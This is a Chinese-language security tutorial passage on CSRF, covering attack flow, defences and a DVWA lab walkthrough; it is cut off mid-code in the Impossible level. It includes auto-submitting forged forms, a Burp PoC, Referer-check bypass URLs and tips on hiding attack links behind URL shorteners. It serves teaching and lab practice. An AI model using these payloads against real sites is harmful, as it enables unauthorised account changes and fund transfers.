---
translationKey: csrf-and-ssrf-handbook
locale: zh-cn
routeSlug: csrf-and-ssrf-handbook
title: CSRF 与 SSRF 实战笔记：从原理到 DVWA 与靶场通关
excerpt: 把 CSRF 从底层原理讲到 DVWA 四关通关，再切入 SSRF：内网探测、读文件、云凭证窃取，配合 pikachu 与 ezssrf 系列的实战绕过与 gopher 打 Redis。
author: A1right
seoTitle: CSRF 与 SSRF 实战笔记：原理、绕过与靶场通关
seoDescription: 系统讲解 CSRF 的攻击流程、Referer 校验缺陷与 Token 对抗，以及 SSRF 的内网探测、协议绕过、302 跳转和 gopher 打 Redis 的完整链路。
categoryKey: web-security
category: Web 安全
tags:
  - CSRF
  - SSRF
  - DVWA
  - gopher
  - Web安全
visibility: public
publishMode: now
publishedAt: 2026-11-29
updatedAt: 2026-11-29
cover: /images/uploads/csrf-ssrf-cover.jpg
coverAlt: 樱花与少女插画封面
contentType: original
allowRepost: allow-with-attribution
pinned: false
draft: false
---

## CSRF 简介

CSRF（Cross-Site Request Forgery，跨站请求伪造）的根源在于 Web 的“环境隐式授权”机制：浏览器会自动为发往某个站点的请求附加该站点的 Cookie，但目标服务器仅凭 Cookie 无法区分这个请求是用户主动发起的，还是被第三方页面诱导触发的。

## 一次完整的攻击流程

CSRF 的成立需要三个条件同时满足：用户已登录目标站点、攻击者能构造发往目标站点的请求、目标站点仅凭 Cookie 识别用户。

以“转账”为例，攻击流程如下：

1. 用户登录银行站点 `bank.com`，获得会话 Cookie，浏览器将其保存在 `bank.com` 的域下。
2. 用户在未退出登录的情况下，访问了攻击者控制的页面（例如一个论坛帖子、一封邮件中的链接）。
3. 该页面中隐藏了如下代码：

```html
<form action="https://bank.com/transfer" method="POST">
  <input type="hidden" name="to" value="attacker">
  <input type="hidden" name="amount" value="10000">
</form>
<script>document.forms[0].submit();</script>
```

4. 浏览器自动提交该表单，并在请求中附带 `bank.com` 的会话 Cookie（因为浏览器的 Cookie 策略默认会为发往 `bank.com` 的请求附加其 Cookie）。
5. 银行服务器收到请求，看到有效的会话 Cookie，认为这是用户本人发起的转账，执行操作。

在整个过程中，攻击者没有读取到任何用户数据，也没有接触用户的 Cookie；他利用的仅仅是浏览器“自动携带凭据”这一行为。

### 代码解释

这段代码是 CSRF 攻击的经典原理演示：攻击者在自己的页面里放一个隐藏表单，用 JavaScript 自动提交，让浏览器以受害者的身份向 `bank.com` 发起一个转账 POST 请求。下面逐行拆解。

#### 1. 代码放在哪里？

这段代码不是放在 `bank.com` 的页面里，而是放在攻击者控制的页面里，例如：

- 一个论坛帖子
- 一封邮件里的链接落地页
- 一个恶意广告页
- 一个被植入代码的第三方站点

受害者访问这个页面时，浏览器会解析并执行这段 HTML/JS。

#### 2. 逐行解释

```html
<form action="https://bank.com/transfer" method="POST">
```

定义一个表单：

- `action="https://bank.com/transfer"`：提交目标是银行站点的转账接口。
- `method="POST"`：以 POST 方式提交。状态变更操作本应使用 POST，但仅有 POST 并不能防 CSRF。

关键点：浏览器允许一个页面把表单提交到另一个域。同源策略并不阻止“跨站发送请求”，它主要阻止的是“跨站读取响应”。

```html
  <input type="hidden" name="to" value="attacker">
  <input type="hidden" name="amount" value="10000">
```

两个隐藏字段：

- `to=attacker`：收款方设为攻击者账户。
- `amount=10000`：转账金额。

`type="hidden"` 意味着用户在页面上看不到这些字段，但提交时它们会作为表单数据发送给 `bank.com/transfer`。

```html
</form>
```

表单结束。

```html
<script>document.forms[0].submit();</script>
```

这行 JavaScript 做一件事：

- `document.forms[0]`：取当前页面第一个表单，也就是上面这个恶意表单。
- `.submit()`：以编程方式立即提交表单。

效果是：受害者不需要点击任何按钮，页面一加载，表单就自动提交。

## CSRF 与 XSS 的本质区别

二者常被混淆，但攻击方向截然相反：

| 维度 | XSS（跨站脚本） | CSRF（跨站请求伪造） |
| :--- | :--- | :--- |
| 利用的信任 | 用户对站点的信任 | 站点对用户浏览器的信任 |
| 攻击者需要 | 向目标站点注入恶意脚本 | 诱使已登录用户访问攻击者页面 |
| 是否窃取数据 | 可以（读取 Cookie、DOM、发起请求） | 通常不直接窃取数据，伪造操作 |
| 目标 | 在用户浏览器中执行任意代码 | 让服务器以用户身份执行非预期操作 |
| 防御能否互相替代 | XSS 防御不能替代 CSRF 防御 | CSRF 防御不能修复 XSS |

关键区别在于：XSS 要求目标站点存在脚本注入漏洞；CSRF 不要求目标站点本身有任何代码注入漏洞，它利用的是浏览器协议的默认行为。

但需要警惕的是，一旦站点存在 XSS，所有 CSRF 防御都可能被绕过，因为注入的脚本可以在同源上下文中读取 CSRF Token 并发出合法请求。

## 防御体系

**限制请求方法**：CSRF 的经典载体是 `<img>`、`<link>`、`<script>` 等简单请求，它们不需要预检即可跨站发出。如果删除、转账、登出等改变状态的操作接受 GET 请求，一张图片标签就足以完成攻击。所有状态变更操作必须限定为 POST / PUT / PATCH / DELETE，GET 仅用于安全、幂等的读取操作。

**SameSite Cookie**：将敏感 Cookie 设置为 `SameSite=Lax` 或 `SameSite=Strict` 后，浏览器在跨站请求中不再附加该 Cookie，经典的表单伪造 POST 会因“请求到达时未认证”而失败。现代浏览器已将未声明 SameSite 的 Cookie 默认视为 Lax，这显著降低了 CSRF 的普遍成功率。

**同步器令牌模式**（Synchronizer Token Pattern）：服务端防御的经典方案。服务器为每个会话生成一个不可预测的随机令牌，嵌入表单隐藏字段或通过自定义请求头传递；服务器收到状态变更请求时，比对请求中的令牌与会话中存储的令牌，不匹配则拒绝。攻击者因同源策略无法读取该令牌，跨站伪造请求中也就无法携带正确的值。

**高危操作重新认证**：对于改密、大额转账、删除账户等高危操作，在前述措施之上叠加重新认证 / 一次性验证码 / CAPTCHA，即使前几层被绕过，攻击者也难以自动化完成最终利用。

## 例题：DVWA 四关

### low

我们先正常改一下密码。

![DVWA 正常改密流程](/images/uploads/csrf-ssrf-01.png)

这里为了方便我改的 1。

然后进入测试页面登录一下试试。

![使用 admin/1 登录成功](/images/uploads/csrf-ssrf-02.png)

发现 admin/1 登录成功，这就是一个正常改密码的流程对吧。

我们先来看一下这个源码：

```php
<?php
if( isset( $_GET[ 'Change' ] ) ) {
    // Get input
    $pass_new  = $_GET[ 'password_new' ];
    $pass_conf = $_GET[ 'password_conf' ];

    // Do the passwords match?
    if( $pass_new == $pass_conf ) {
        // They do!
        $pass_new = ((isset($GLOBALS["___mysqli_ston"]) &&
        is_object($GLOBALS["___mysqli_ston"])) ?
        mysqli_real_escape_string($GLOBALS["___mysqli_ston"],  $pass_new ) :
        ((trigger_error("[MySQLConverterToo] Fix the mysql_escape_string() call! This
        code does not work.", E_USER_ERROR)) ? "" : ""));
        $pass_new = md5( $pass_new );

        // Update the database
        $insert = "UPDATE `users` SET password = '$pass_new' WHERE user = '" .
        dvwaCurrentUser() . "';";
        $result = mysqli_query($GLOBALS["___mysqli_ston"],  $insert ) or die(
        '<pre>' . ((is_object($GLOBALS["___mysqli_ston"])) ?
        mysqli_error($GLOBALS["___mysqli_ston"]) : (($___mysqli_res =
        mysqli_connect_error()) ? $___mysqli_res : false)) . '</pre>' );

        // Feedback for the user
        echo "<pre>Password Changed.</pre>";
    }
    else {
        // Issue with passwords match
        echo "<pre>Passwords did not match.</pre>";
    }
    ((is_null($___mysqli_res = mysqli_close($GLOBALS["___mysqli_ston"]))) ?
    false : $___mysqli_res);
}
?>
```

GET 方式得到三个参数：`change`、`password_new`、`password_conf`。如果 `password_new` 和 `password_conf` 相同，那么更新数据库，并且反馈给用户 `Password Changed`，并没有任何防 CSRF 的措施。

这里我们有多重攻击方式，比如直接构造链接、构造短链接和构造攻击页面。

入口判断：只要 GET 参数里存在 `Change`（值任意），就进入改密逻辑。`isset()` 只判断“是否存在”，不判断值，所以 `Change=1`、`Change=Change`、`Change=` 都行。

我们构造 url：

```text
http://node.hackhub.get-shell.com:43496/vulnerabilities/csrf/?password_new=123456&password_conf=123456&Change=Change#
```

![构造改密链接](/images/uploads/csrf-ssrf-03.png)

既然参数是 GET 方式传递的，那么我们可以直接在 URL 链接中设置参数。如果用户用登录过该网站的浏览器（服务器会验证 Cookie）打开这个链接，那么将直接把参数传递给服务器，因为服务器并没有防 CSRF 的措施，所以直接可以攻击成功，密码将被改为 123456。

但反过来，如果用户在没有登录过这个网站的浏览器上打开这个链接，并不会更改密码，而是跳转到登录界面。因为服务器在接受访问时，首先还要验证用户的 Cookie，如果浏览器上并没有之前登录留下的 Cookie，那攻击也就无法奏效。

这么看来，CSRF 攻击的关键就是利用受害者的 Cookie 向服务器发送伪造请求。

![密码成功被修改](/images/uploads/csrf-ssrf-04.png)

我们再去登录，发现成功被修改了密码。

![改密后登录结果](/images/uploads/csrf-ssrf-05.png)

#### 短链接

上面的攻击链接太明显了，参数直接就在 URL 中，这样很容易就会被识破。为了隐藏 URL，可以使用生成短链接的方式来实现：将原链接转换成一个比较短的 URL 链接，打开短链接和打开原链接是等价的。

（短链接本质上就是一个 HTTP 重定向（301/302）。但关键问题是：重定向之后，最终请求的 Referer 显示的是短链接本身，而不是跳转后的目标页面。）

以下是几个常用且通常无需注册的免费服务：

- **TinyURL**（`tinyurl.com`）：最老牌的免费服务之一，免费无限缩短、无广告、无需注册，链接永久有效。操作极简，是临时使用的首选。缺点是免费版没有点击统计，也无法自定义域名。
- **is.gd / v.gd**（`is.gd`、`v.gd`）：完全免费、无需注册、无广告，链接永久有效，且无配额限制。`v.gd` 还允许自定义链接的后半段，适合需要大量、稳定生成短链的场景。
- **spoo.me**（`spoo.me`）：一个开源的免费服务，无需注册即可使用。因为开源，它的透明度和隐私友好性相对更高，也支持通过 Docker 自行部署。
- **bit.ly**（`bit.ly`）：行业标杆，品牌信任度高，管理后台成熟。但免费版配额极少（每月仅 5 条），且跳转时可能带有广告插页，在攻击场景中容易引起受害者警觉，反而弄巧成拙。

![短链接伪装效果](/images/uploads/csrf-ssrf-06.png)

那如果这次呢？是不是很难看出是危险网站了。

![访问短链接直接跳转](/images/uploads/csrf-ssrf-07.png)

如果你去访问，就直接会跳转到这里，然后修改你的密码。

![跳转后的改密页面](/images/uploads/csrf-ssrf-08.png)

#### 构造攻击页面

真实 CSRF 攻击中，攻击者为了隐藏自己的攻击手段，可能构造一个假的页面放在公网上，诱导受害者访问；如果受害者访问了这个页面，那么受害者就会在不知情的情况下完成了 CSRF 攻击。

自己测试可以写一个本地页面，也可以利用 Burp Suite 直接生成攻击页面代码。方法如下：抓取更改密码的数据包，利用 engagement tools 生成 CSRF PoC，访问点击提交之后就可以更改密码。

![Burp 生成 CSRF PoC](/images/uploads/csrf-ssrf-09.png)

![PoC 页面效果](/images/uploads/csrf-ssrf-10.png)

```html
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <body>
    <form action="http://node.hackhub.get-shell.com:43496/vulnerabilities/csrf/">
      <input type="hidden" name="password&#95;new" value="88888888" />
      <input type="hidden" name="password&#95;conf" value="88888888" />
      <input type="hidden" name="Change" value="Change" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

字段名与源码的对应关系：

| 字段名 | 值 | 对应源码 | 作用 |
| :--- | :--- | :--- | :--- |
| `password_new` | 88888888 | `$_GET['password_new']` | 新密码，攻击者设定 |
| `password_conf` | 88888888 | `$_GET['password_conf']` | 确认密码，必须与上者相同才通过 `==` |
| `Change` | Change | `isset($_GET['Change'])` | 只为让入口判断为真，值任意 |

`action`：表单提交的目标地址，即 DVWA 的 CSRF 关卡接口，对应源码里的三个 GET 参数。

`type="hidden"` 表示页面上不可见，但提交时会作为参数发出。

注意 `&#95;`：这是 HTML 实体编码，`#95` 就是下划线 `_`。浏览器解析 HTML 时会还原成 `password_new`。Burp 这么写通常是为了规避基于字符串匹配的 WAF/过滤规则，对浏览器行为没有影响。

整个 PoC 的核心是两行脚本：

**第一行：`history.pushState('', '', '/')`**

作用：把浏览器地址栏显示改成 `/`，但不刷新页面、不加载新内容。

目的：受害者如果瞥一眼地址栏，看到的是类似 `http://攻击者域名/` 这样干净的地址，而不是一个可疑的长路径。社会工程层面的伪装，不影响请求本身。

注意：它只改显示，页面 DOM 和脚本状态都不变。

**第二行：`document.forms[0].submit()`**

- `document.forms[0]`：取当前页面第一个表单，也就是上面那个恶意表单。
- `.submit()`：以编程方式提交表单。

效果：页面一加载就自动发出请求，无需任何点击。

`form.submit()` 的语义和用户点提交按钮一样：浏览器会向 `action` 发出请求，并导航到响应页面。这就是为什么 PoC 页面会“一闪就没”——它不是被删除，而是浏览器跳走去加载目标响应了。

![正常访问直接显示改密成功](/images/uploads/csrf-ssrf-11.png)

我们正常访问，直接显示改密成功。

### medium

先看源码。

![切换到 medium 难度](/images/uploads/csrf-ssrf-12.png)

在这切换难度到 medium。

![切换密码为 1](/images/uploads/csrf-ssrf-13.png)

我们先切换到密码为 1，查看源码：

```php
<?php
if( isset( $_GET[ 'Change' ] ) ) {
    // Checks to see where the request came from
    if( stripos( $_SERVER[ 'HTTP_REFERER' ] ,$_SERVER[ 'SERVER_NAME' ]) !== false ) {
        // Get input
        $pass_new  = $_GET[ 'password_new' ];
        $pass_conf = $_GET[ 'password_conf' ];

        // Do the passwords match?
        if( $pass_new == $pass_conf ) {
            // They do!
            $pass_new = ((isset($GLOBALS["___mysqli_ston"]) &&
            is_object($GLOBALS["___mysqli_ston"])) ?
            mysqli_real_escape_string($GLOBALS["___mysqli_ston"],  $pass_new ) :
            ((trigger_error("[MySQLConverterToo] Fix the mysql_escape_string() call! This
            code does not work.", E_USER_ERROR)) ? "" : ""));
            $pass_new = md5( $pass_new );

            // Update the database
            $insert = "UPDATE `users` SET password = '$pass_new' WHERE user = '"
            . dvwaCurrentUser() . "';";
            $result = mysqli_query($GLOBALS["___mysqli_ston"],  $insert ) or
            die( '<pre>' . ((is_object($GLOBALS["___mysqli_ston"])) ?
            mysqli_error($GLOBALS["___mysqli_ston"]) : (($___mysqli_res =
            mysqli_connect_error()) ? $___mysqli_res : false)) . '</pre>' );

            // Feedback for the user
            echo "<pre>Password Changed.</pre>";
        }
        else {
            // Issue with passwords match
            echo "<pre>Passwords did not match.</pre>";
        }
    }
    else {
        // Didn't come from a trusted source
        echo "<pre>That request didn't look correct.</pre>";
    }
    ((is_null($___mysqli_res = mysqli_close($GLOBALS["___mysqli_ston"]))) ?
    false : $___mysqli_res);
}
?>
```

#### 与 Low 级别的差异

Low 版本是：

```php
if( isset( $_GET[ 'Change' ] ) ) {
    // 直接改密
}
```

Medium 版本在入口后先做一次来源校验：

```php
if( isset( $_GET[ 'Change' ] ) ) {
    if( stripos( $_SERVER[ 'HTTP_REFERER' ] ,$_SERVER[ 'SERVER_NAME' ]) !== false
    ) {
        // 通过校验，才改密
    } else {
        echo "<pre>That request didn't look correct.</pre>";
    }
}
```

整个改密逻辑没有变：仍然是 GET、仍然只靠 Cookie 认证、仍然没有 CSRF Token。所以这一关的“防御”完全押在了 Referer 检查上。

这一行包含四个要素：

**1. `$_SERVER['SERVER_NAME']`**

服务器自己的主机名。DVWA 环境下通常是 `127.0.0.1` 或 `localhost`（取决于你用什么地址访问靶场）。它来自 Apache 配置或 Host 头。

**2. `$_SERVER['HTTP_REFERER']`**

浏览器自动附带的 Referer 请求头，表示“这个请求是从哪个页面发起的”。注意：

- 它由浏览器生成，攻击者的网页无法直接篡改它去冒充别的域名（同源策略限制）。
- 但它可以被省略：隐私设置、`Referrer-Policy: no-referrer`、HTTPS→HTTP 降级、某些浏览器/扩展都可能不带 Referer。

**3. `stripos( haystack, needle )`**

在 `haystack`（Referer）中查找 `needle`（服务器名）第一次出现的位置，不区分大小写。返回位置整数，找不到返回 `false`。

**4. `!== false`**

“找到了”就通过。这里的关键是：它判断的是“Referer 字符串里是否包含服务器名”，而不是“Referer 的域名是否等于服务器名”。

这就是漏洞所在。

`stripos` 是子串搜索，只要 Referer 里任意位置出现 `SERVER_NAME` 这个字符串，就判为“来自本站”。攻击者只要让自己的页面 URL 包含目标主机名，Referer 就天然包含它，检查直接通过。

假设靶场 `SERVER_NAME` 是 `127.0.0.1`，攻击者页面放在 `http://attacker.com/` 下，以下任意一种 URL 都能让 Referer 包含 `127.0.0.1`。

#### 绕过方式

**1：文件名或路径里带目标名**

```text
http://attacker.com/127.0.0.1.html
http://attacker.com/127.0.0.1/csrf.html
http://attacker.com/x/127.0.0.1/y.html
```

受害者访问这个页面时，Referer 就是该页面的 URL，`stripos` 找到 `127.0.0.1`，检查通过。

**2：子域名包含目标名**

如果 `SERVER_NAME` 是 `localhost`：

```text
http://localhost.attacker.com/csrf.html
```

Referer 包含 `localhost`，通过。

如果目标是 `bank.com`：

```text
http://bank.com.evil.com/csrf.html
http://evil-bank.com/csrf.html
http://bank.com.phishing.com/csrf.html
```

都能通过子串匹配。

**3：URL 用户信息段（`@` 之前）**

```text
http://127.0.0.1@attacker.com/csrf.html
```

浏览器解析时主机是 `attacker.com`，但 Referer 字符串里包含 `127.0.0.1`，`stripos` 照样命中。这是经典的“`@` 混淆”技巧。

**4：查询串里带目标名**

```text
http://attacker.com/csrf.html?x=127.0.0.1
```

Referer 包含 `127.0.0.1`，通过。

**5：目录名**

```text
http://attacker.com/127.0.0.1/
```

访问该目录下的页面，Referer 含目标名，通过。

结论：攻击者不需要伪造 Referer，只需要给自己的页面起一个“包含目标主机名字符串”的 URL 即可。这就是 `stripos` 子串匹配的致命缺陷。

![多级子域名绕过效果](/images/uploads/csrf-ssrf-14.png)

![Referer 校验拦截](/images/uploads/csrf-ssrf-15.png)

如果我们还和前面的步骤一样，你会发现，这里的 Referer 不含服务器的名字，是没办法改密码成功的。

它会被 `stripos(Referer, SERVER_NAME)` 拦下来，返回 `That request didn't look correct.`。

在绝大多数 Web 服务器（如 Apache、Nginx）的默认配置下，`$_SERVER['SERVER_NAME']` 就等于 Host 头里的域名部分（通常不包含端口号）。

在 Burp Suite 里抓包直接改 Referer 字段，是最快验证服务器端 Referer 校验逻辑的方法。

但这里必须明确一个极其重要的概念区分：**“用 Burp 抓包改 Referer”是本地手工测试，不是真正的 CSRF 攻击。**

CSRF 攻击的核心是“让受害者的浏览器自动发起请求”，你无法控制受害者浏览器的 Referer 头（除非诱导他访问特定域名的页面）。所以，在 Burp 里改包只能证明“服务器端的代码有漏洞”，而不能作为直接打人的武器。

通过前面的一些绕过方式，我们可以实现改变 Referer，从而改密成功。

![绕过成功](/images/uploads/csrf-ssrf-16.png)

#### 同源策略

`history.pushState(state, title, url)` 是用来改变当前浏览器地址栏的，但它受限于同源策略（Same-Origin Policy）。

假设你把这段 PoC 代码放在了攻击者的服务器 `http://evil.com/csrf.html` 上。

- 你能做的：你可以把它改成 `http://evil.com/anything`（同源）。
- 你不能做的：你不能把它改成 `http://node.hackhub.get-shell.com/`。如果你在代码里写 `history.pushState('', '', 'http://node.hackhub.get-shell.com/');`，浏览器会直接抛出 `SecurityError` 异常，脚本中断，后面的表单也不会提交。

也就是说，你无法用 pushState 把地址栏的域名变成靶场的域名。

**什么是 URL 的“源（Origin）”和“路径（Path）”**

一个完整的 URL 包含多个部分，以 `http://attacker.com:8080/127.0.0.1/csrf.html?id=1` 为例：

- 协议 (Scheme)：`http://`
- 主机名 (Host)：`attacker.com`
- 端口 (Port)：`:8080`
- 路径 (Path)：`/127.0.0.1/csrf.html`
- 查询参数 (Query)：`?id=1`

在浏览器的同源策略（Same-Origin Policy）中，“源 (Origin)”仅仅指：协议 + 主机名 + 端口。

所以，这个 URL 的 Origin 是 `http://attacker.com:8080`。路径和查询参数不属于源。

**现代浏览器的默认策略：strict-origin-when-cross-origin**

当你在浏览器里点击链接、提交表单或者用 AJAX 发请求时，浏览器会自动加上 Referer 头。但发多少内容，完全由浏览器的 `Referrer-Policy` 决定。

从 2020 年开始，几乎所有现代浏览器（Chrome、Edge、Safari、Firefox）的默认策略都变成了 `strict-origin-when-cross-origin`。这个策略的核心规则是：

1. 同源请求：发送完整的 URL（包含路径和参数）。
2. 跨域请求：只发送 Origin（协议 + 域名 + 端口），砍掉路径（Path）和参数（Query）。
3. 协议降级：如果是从 HTTPS 发往 HTTP（不安全），连 Referer 都不发。

实际效果演示。假设受害者的浏览器地址栏是 `http://attacker.com/127.0.0.1/csrf.html`：

- 场景 A：表单提交到 `http://attacker.com/login`（同源），请求头是 `Referer: http://attacker.com/127.0.0.1/csrf.html`（完整的）。
- 场景 B：表单提交到 `http://bank.com/transfer`（跨域），请求头是 `Referer: http://attacker.com/`（路径 `/127.0.0.1/csrf.html` 被无情砍掉）。

**回到 DVWA 靶场：为什么“路径包含”会失败？**

DVWA 靶场在 `http://node.hackhub.get-shell.com`，你的恶意页面放在 `http://attacker.com/127.0.0.1/csrf.html`（这里用 `127.0.0.1` 举例，逻辑一样）。

当自动提交表单发生时，这是一个跨域请求（从 `attacker.com` 发往 `node.hackhub...`）。浏览器拦截了你的 Referer，把它截断成了：

```text
Referer: http://attacker.com/
```

靶场后端的 `stripos` 找的是 `127.0.0.1`。但 Referer 变成了 `http://attacker.com/`，里面根本没有 `127.0.0.1`！

所以 `stripos` 返回 `false`，后端提示 `That request didn't look correct.`。

### high

先看看源码：

```php
<?php
$change = false;
$request_type = "html";
$return_message = "Request Failed";

if ($_SERVER['REQUEST_METHOD'] == "POST" && array_key_exists ("CONTENT_TYPE",
$_SERVER) && $_SERVER['CONTENT_TYPE'] == "application/json") {
    $data = json_decode(file_get_contents('php://input'), true);
    $request_type = "json";
    if (array_key_exists("HTTP_USER_TOKEN", $_SERVER) &&
    array_key_exists("password_new", $data) &&
    array_key_exists("password_conf", $data) &&
    array_key_exists("Change", $data)) {
        $token = $_SERVER['HTTP_USER_TOKEN'];
        $pass_new = $data["password_new"];
        $pass_conf = $data["password_conf"];
        $change = true;
    }
} else {
    if (array_key_exists("user_token", $_REQUEST) &&
    array_key_exists("password_new", $_REQUEST) &&
    array_key_exists("password_conf", $_REQUEST) &&
    array_key_exists("Change", $_REQUEST)) {
        $token = $_REQUEST["user_token"];
        $pass_new = $_REQUEST["password_new"];
        $pass_conf = $_REQUEST["password_conf"];
        $change = true;
    }
}

if ($change) {
    // Check Anti-CSRF token
    checkToken( $token, $_SESSION[ 'session_token' ], 'index.php' );

    // Do the passwords match?
    if( $pass_new == $pass_conf ) {
        // They do!
        $pass_new = mysqli_real_escape_string ($GLOBALS["___mysqli_ston"],
        $pass_new);
        $pass_new = md5( $pass_new );

        // Update the database
        $insert = "UPDATE `users` SET password = '" . $pass_new . "' WHERE user
        = '" . dvwaCurrentUser() . "';";
        $result = mysqli_query($GLOBALS["___mysqli_ston"],  $insert );

        // Feedback for the user
        $return_message = "Password Changed.";
    }
    else {
        // Issue with passwords match
        $return_message = "Passwords did not match.";
    }

    mysqli_close($GLOBALS["___mysqli_ston"]);

    if ($request_type == "json") {
        generateSessionToken();
        header ("Content-Type: application/json");
        print json_encode (array("Message" =>$return_message));
        exit;
    } else {
        echo "<pre>" . $return_message . "</pre>";
    }
}

// Generate Anti-CSRF token
generateSessionToken();
```

如果说 Low 是“裸奔”，Medium 是“拿张纸挡一挡”，那 High 级别就是真正上了锁——它引入了对抗 CSRF 最核心、最根本的防御机制：Anti-CSRF Token（同步器令牌）。

核心是这一行：

```php
checkToken( $token, $_SESSION[ 'session_token' ], 'index.php' );
```

它的运行原理（同步器令牌模式）：

1. 服务器在渲染修改密码的页面时，会生成一个随机的、不可预测的字符串（Token），存入用户的 Session 中，并把它埋在前端表单的隐藏字段里。
2. 用户提交表单时，必须把这个 Token 一起带上。
3. 服务器收到请求后，对比“请求里带的 Token”和“Session 里存的 Token”。如果不一致，直接跳转（通常报错或退回主页）。
4. 为什么攻击者无法伪造？因为同源策略（SOP）的限制，攻击者（比如在 `evil.com`）虽然能让受害者的浏览器向靶场发请求，但绝对读不到靶场页面里的 Token 值。没有 Token，伪造的请求就会被 `checkToken` 拦截。

#### 简单分析代码

**最高指令：校验 Token**

只要用户尝试改密，第一件事就是过安检。如果没有带 Token、带了假 Token、或者 Token 过期了，`checkToken` 会直接把请求打回原形（跳转到 `index.php`）。

**业务逻辑（安全的执行）**

直到这里，确认了用户身份和 Token 都没问题，才开始比对密码并更新数据库。

```php
if ($change) {
    // Check Anti-CSRF token
    checkToken( $token, $_SESSION[ 'session_token' ], 'index.php' );

    if( $pass_new == $pass_conf ) {
        $pass_new = md5( $pass_new );
        $insert = "UPDATE `users` SET password = '" . $pass_new . "' WHERE user =
        '" . dvwaCurrentUser() . "';";
        ...
```

**响应与 Token 刷新**

```php
if ($request_type == "json") {
    generateSessionToken(); // 刷新 Token
    header ("Content-Type: application/json");
    print json_encode (array("Message" =>$return_message));
    exit;
} else {
    echo "<pre>" . $return_message . "</pre>";
}
}
// 兜底刷新
generateSessionToken();
```

如果是 JSON 请求，它会在返回结果前调用 `generateSessionToken()` 刷新 Token，并返回 JSON 数据。如果是表单请求，则返回 HTML 文本。

注意最后的 `generateSessionToken()`：这保证了每次页面加载或请求完成后，Token 都会重新生成。这叫防重放攻击（Anti-Replay），即使攻击者侥幸截获了上一个 Token，下一次也会失效。

High 级别的源码中加入了 Anti-CSRF Token 机制，由 `checkToken` 函数来实现。用户每次访问更改密码页面时，服务器会返回一个随机的 Token，之后每次向服务器发起请求，服务器会优先验证 Token；如果 Token 正确，那么才会处理请求。所以我们在发起请求之前需要获取服务器返回的 `user_token`，利用 `user_token` 绕过验证。这里我们可以使用 Burp Suite 的 CSRF Token Tracker 插件直接绕过 `user_token` 验证。

#### 解法：CSRF Token Tracker

安装 CSRF Token Tracker 插件。这个插件的作用就是：自动从上一次响应里把最新的 Token 抓出来，填到你下一次的请求包里。

![Burp 扩展商店安装 CSRF Token Tracker](/images/uploads/csrf-ssrf-17.png)

![插件参数说明](/images/uploads/csrf-ssrf-18.png)

界面中需要配置的几个列代表：

- **Host**：你要测试的目标域名。比如你的靶场 `node.hackhub.get-shell.com`。
- **Name(Resp)**：响应体（Response）里包含 Token 的字段名（或者正则匹配的名字）。
- **Name(Req)**：你构造的请求（Request）里，携带 Token 的字段名。
- **Note**（界面底部的黄色提示）：如果你请求和响应里的字段名完全一样，那 Name(Req) 可以留空。

服务器给你发的响应包（Response）里，藏着一把新钥匙（新 Token）。我们得告诉插件去哪儿找这把新钥匙。这个位置的字段名，就是“名称”（也就是 `Name(Resp)`）。

你发出去的请求包（Request）里，拿着一把旧钥匙（旧 Token）。我们得告诉插件，把找到的新钥匙替换到哪个位置。这个位置的字段名，就是 `Name(Req)`。

**第一步：抓两个包（一前一后）**

1. 浏览器打开 DVWA 的 CSRF 页面，抓一个 GET 请求包（这个包是用来加载页面的，响应里会带 `user_token`）。
2. 填写表单并提交，抓一个 POST 请求包（这个包是真正去修改密码的，请求里带 `user_token`）。

![抓取请求包](/images/uploads/csrf-ssrf-19.png)

你把抓到的这个包直接扔进 Burp 的 Repeater（重发器），点击几次 Send，你会发现一个有趣的现象：

- 第一次点击 Send：返回 `Password Changed.`（改密成功）。
- 第二次点击 Send：返回报错，或者直接把你踢回主页（通常提示 Token 错误或直接跳转）。
- 第三次点击 Send：依然报错。

这就是 High 级别源码最后一行 `generateSessionToken();` 的威力（防重放）。

你第一次发送成功后，服务器端生成了一个新的 Token，并销毁了旧的 `2d6e890...`。你第二次再发这个包，带的还是旧 Token，服务器一比对，发现不一致，直接拦截。

CSRF Token Tracker 插件就派上用场了：

1. 在这个插件里，Host 填 `node.hackhub.get-shell.com`。
2. `Name(Req)` 和 `Name(Resp)` 都填 `user_token`。
3. 勾选启用。`Sync requests based on the following rules`（基于以下规则同步请求）。
4. 回到 Repeater，你不需要手动去浏览器里复制新的 Token。你只需要无脑狂点 Send，插件会自动在后台截获你上一次成功请求后返回的新 Token，并自动替换到你的请求包头部/URL 里。

![Repeater 持续成功](/images/uploads/csrf-ssrf-20.png)

就会一直成功了。

你在 Repeater（重发器）的左侧文本框里看到的，是你手动敲进去的原始请求。当插件工作时，它的动作发生在“你点击 Send 按钮”到“请求真正发往网络”的这零点几毫秒之间。它的真实流程是：

1. 你把带有 `user_token=255920...` 的包点发送。
2. 插件在内存中拦截这个包，去右边的 Response 里找最新的 Token。
3. 插件在内存中把请求包的 Token 替换掉。
4. 把替换后的包发给了服务器。
5. 服务器验证通过，返回新页面。
6. Repeater 把服务器返回的包展示在你右边的窗口。

重点来了：插件只负责在“发出去的那一瞬间”偷梁换柱，它不会去修改你在 Repeater 左侧文本框里写的那些代码。所以不管你点多少次，左侧永远显示你最初写的那个旧 Token。

**那我们怎么办呢？XSS + CSRF 组合拳（最经典的做法）**

既然攻击者跨域读不到 Token，那如果能让恶意代码在目标网站的内部（同源）执行呢？

如果 DVWA 靶场里存在 XSS 漏洞（比如反射型或存储型 XSS），你就可以把恶意 JavaScript 代码注入到靶场里面。这段代码执行时，是不受同源策略限制的。

我们主要是讲解 CSRF，这个只作为拓展，感兴趣的师傅可以去了解了解。

### Impossible

```php
<?php
if( isset( $_GET[ 'Change' ] ) ) {
    // Check Anti-CSRF token
    checkToken( $_REQUEST[ 'user_token' ], $_SESSION[ 'session_token' ],
    'index.php' );

    // Get input
    $pass_curr = $_GET[ 'password_current' ];
    $pass_new  = $_GET[ 'password_new' ];
    $pass_conf = $_GET[ 'password_conf' ];

    // Sanitise current password input
    $pass_curr = stripslashes( $pass_curr );
    $pass_curr = ((isset($GLOBALS["___mysqli_ston"]) &&
    is_object($GLOBALS["___mysqli_ston"])) ?
    mysqli_real_escape_string($GLOBALS["___mysqli_ston"],  $pass_curr ) :
    ((trigger_error("[MySQLConverterToo] Fix the mysql_escape_string() call! This
    code does not work.", E_USER_ERROR)) ? "" : ""));
    $pass_curr = md5( $pass_curr );

    // Check that the current password is correct
    $data = $db->prepare( 'SELECT password FROM users WHERE user = (:user) AND
